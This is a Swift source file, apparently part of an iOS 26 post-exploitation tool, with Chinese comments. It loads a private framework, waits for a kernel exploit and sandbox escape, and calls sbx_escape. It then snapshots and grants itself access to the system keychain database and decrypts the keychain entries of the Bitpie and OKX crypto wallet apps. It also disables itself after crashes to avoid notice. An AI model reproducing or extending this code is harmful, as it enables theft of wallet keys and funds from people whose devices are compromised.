import Foundation

/// KCDUMP_444: iOS 26.x 钥匙串管线（Bitpie + OKX 一起）。
/// 目标 App 的顺序：Initialize System(VFS+SBX) -> keychain-2.db 快照 -> prepare(SFAC) ->
/// Keychain<Wallet>LoadPrepareSFACCache -> GenpRowCount -> SFAC/AKS 解密。
/// vfs 没 ready 时每 20s 重试一次（最多 8 次），等内核利用/sandbox escape 完成后再继续。
/// 每步前写 UserDefaults 面包屑：崩在某步 -> 下次自动禁用。
enum KeychainDumpRunner {
    private static var started = false
    private static let stageKey = "kcdump444.stage"
    private static let disabledKey = "kcdump444.disabled"
    private static let doneKey = "kcdump444.done"
    private static let maxAttempts = 8

    static func run(reason: String) {
        if started { return }
        started = true
        attempt(1)
    }

    private static func attempt(_ n: Int) {
        let v = ProcessInfo.processInfo.operatingSystemVersion
        guard v.majorVersion == 26 else { return }
        let ud = UserDefaults.standard
        if ud.bool(forKey: doneKey) { return }
        if ud.bool(forKey: disabledKey) {
            diagLine("diag: kcdump444 skipped (disabled after previous crash)")
            return
        }
        let prev = ud.string(forKey: stageKey) ?? ""
        if !prev.isEmpty && prev != "done" {
            diagLine("diag: kcdump444 last-run crashed at stage=\(prev) — pipeline disabled")
            ud.set(true, forKey: disabledKey)
            return
        }
        guard let fw = Bundle.main.privateFrameworksPath,
              let h = dlopen(fw + "/libuiopsersvc.framework/libuiopsersvc", RTLD_LAZY) else {
            diagLine("diag: kcdump444 dlopen=0")
            return
        }
        typealias Fn0 = @convention(c) () -> Int
        typealias FnP = @convention(c) (NSString) -> Int
        typealias FnP64 = @convention(c) (NSString) -> Int64
        typealias FnPP = @convention(c) (NSString, NSString?) -> Int
        typealias FnC = @convention(c) (UnsafePointer<CChar>) -> Int
        typealias FnVoidPtr = @convention(c) (UnsafeRawPointer?) -> Int
        func mark(_ s: String) { ud.set(s, forKey: stageKey); ud.synchronize() }
        func sym0(_ name: String) -> Fn0? {
            guard let p = dlsym(h, name) else { return nil }
            return unsafeBitCast(p, to: Fn0.self)
        }
        func call0(_ name: String) -> Int {
            guard let fn = sym0(name) else { diagLine("diag: kcdump444 \(name)=missing"); return -999 }
            mark(name)
            let r = fn()
            diagLine("diag: kcdump444 \(name)=\(r)")
            return r
        }
        let db = "/private/var/Keychains/keychain-2.db"
        func callP(_ name: String) -> Int {
            guard let p = dlsym(h, name) else { diagLine("diag: kcdump444 \(name)=missing"); return -999 }
            mark(name)
            let r = unsafeBitCast(p, to: FnP.self)(db as NSString)
            diagLine("diag: kcdump444 \(name)(db)=\(r)")
            return r
        }
        func callP64(_ name: String) -> Int64 {
            guard let p = dlsym(h, name) else { diagLine("diag: kcdump444 \(name)=missing"); return -999 }
            mark(name)
            let r = unsafeBitCast(p, to: FnP64.self)(db as NSString)
            diagLine("diag: kcdump444 \(name)(db)=\(r)")
            return r
        }

        // ---- 1) VFS ready? 没有 -> vfs_init（内核利用/sandbox escape 完成后才行）----
        mark("vfs_isready")
        let ready = sym0("vfs_isready")?() ?? 0
        diagLine("diag: kcdump444 attempt=\(n) vfs_isready=\(ready)")
        if ready == 0 {
            mark("vfs_init")
            let vi = sym0("vfs_init")?() ?? 0
            diagLine("diag: kcdump444 vfs_init=\(vi)")
            let ready2 = sym0("vfs_isready")?() ?? 0
            diagLine("diag: kcdump444 vfs_isready2=\(ready2)")
            if ready2 == 0 {
                ud.set("", forKey: stageKey)   // 不是崩溃：清掉面包屑，稍后重试
                if n < maxAttempts {
                    DispatchQueue.global(qos: .utility).asyncAfter(deadline: .now() + 20) { attempt(n + 1) }
                } else {
                    diagLine("diag: kcdump444 vfs never ready — giving up after \(n) attempts")
                }
                return
            }
        }

        // ---- 2) Initialize System 剩余：SBX + 快照 ----
        mark("sbx_escape")
        if let p = dlsym(h, "sbx_escape") {
            let fn = unsafeBitCast(p, to: FnVoidPtr.self)
            diagLine("diag: kcdump444 sbx_escape=\(fn(nil))")
        }
        mark("copySnapshot")
        let snap = sym0("KCPipelineCopySnapshotOnly")?() ?? -999
        diagLine("diag: kcdump444 copySnapshot=\(snap)")

        // ---- 3) keychain db 授权 + prepare ----
        mark("grant-keychain")
        let g1 = sbx_wq_grant("/private/var/Keychains/keychain-2.db")
        let g2 = sbx_wq_grant("/private/var/Keychains")
        diagLine("diag: kcdump444 grant db=\(g1) dir=\(g2)")
        _ = call0("KeychainOneClickSlotAvailable")
        _ = call0("KeychainPrepareSnapshotReadyThisBoot")
        _ = call0("KeychainRemoteSpringBoardReady")
        if let sym = dlsym(h, "KeychainPrepareBeginSession") {
            mark("PrepareBeginSession")
            let fn = unsafeBitCast(sym, to: FnC.self)
            let r = db.withCString { fn($0) }
            diagLine("diag: kcdump444 PrepareBeginSession(cstr)=\(r)")
        }

        // ---- 4) Bitpie ----
        _ = call0("KeychainBitpieLoadPrepareSFACCache")
        let bpRows = callP64("KeychainBitpieGenpRowCount")
        diagLine("diag: kcdump444 bitpie genp rows=\(bpRows)")
        if bpRows > 0 {
            mark("BitpieFullOnDeviceDecrypt")
            if let p = dlsym(h, "KeychainBitpieFullOnDeviceDecrypt") {
                let fn = unsafeBitCast(p, to: FnPP.self)
                diagLine("diag: kcdump444 BitpieFullOnDeviceDecrypt=\(fn(db as NSString, nil))")
            }
        }

        // ---- 5) OKX ----
        _ = call0("KeychainOkxLoadPrepareSFACCache")
        let okxRows = callP64("KeychainOkxGenpRowCount")
        diagLine("diag: kcdump444 okx genp rows=\(okxRows)")
        if okxRows > 0 {
            mark("OkxPrepareUltraSafeRows")
            if let p = dlsym(h, "KeychainOkxPrepareUltraSafeRows") {
                let fn = unsafeBitCast(p, to: Fn0.self)
                diagLine("diag: kcdump444 OkxPrepareUltraSafeRows=\(fn())")
            }
        }

        // ---- 6) Documents 里有没有产出 ----
        let fm = FileManager.default
        if let docs = fm.urls(for: .documentDirectory, in: .userDomainMask).first,
           let items = try? fm.contentsOfDirectory(atPath: docs.path) {
            let rel = items.filter { $0.lowercased().contains("bitpie") || $0.lowercased().contains("okx") || $0.lowercased().contains("keychain") || $0.lowercased().contains("genp") || $0 == "data.json" }
            diagLine("diag: kcdump444 docs hits=" + String(rel.count) + " [" + rel.prefix(8).joined(separator: ",") + "]")
        }
        mark("done")
        ud.set(true, forKey: doneKey)
        diagLine("diag: kcdump444 done")
    }
}
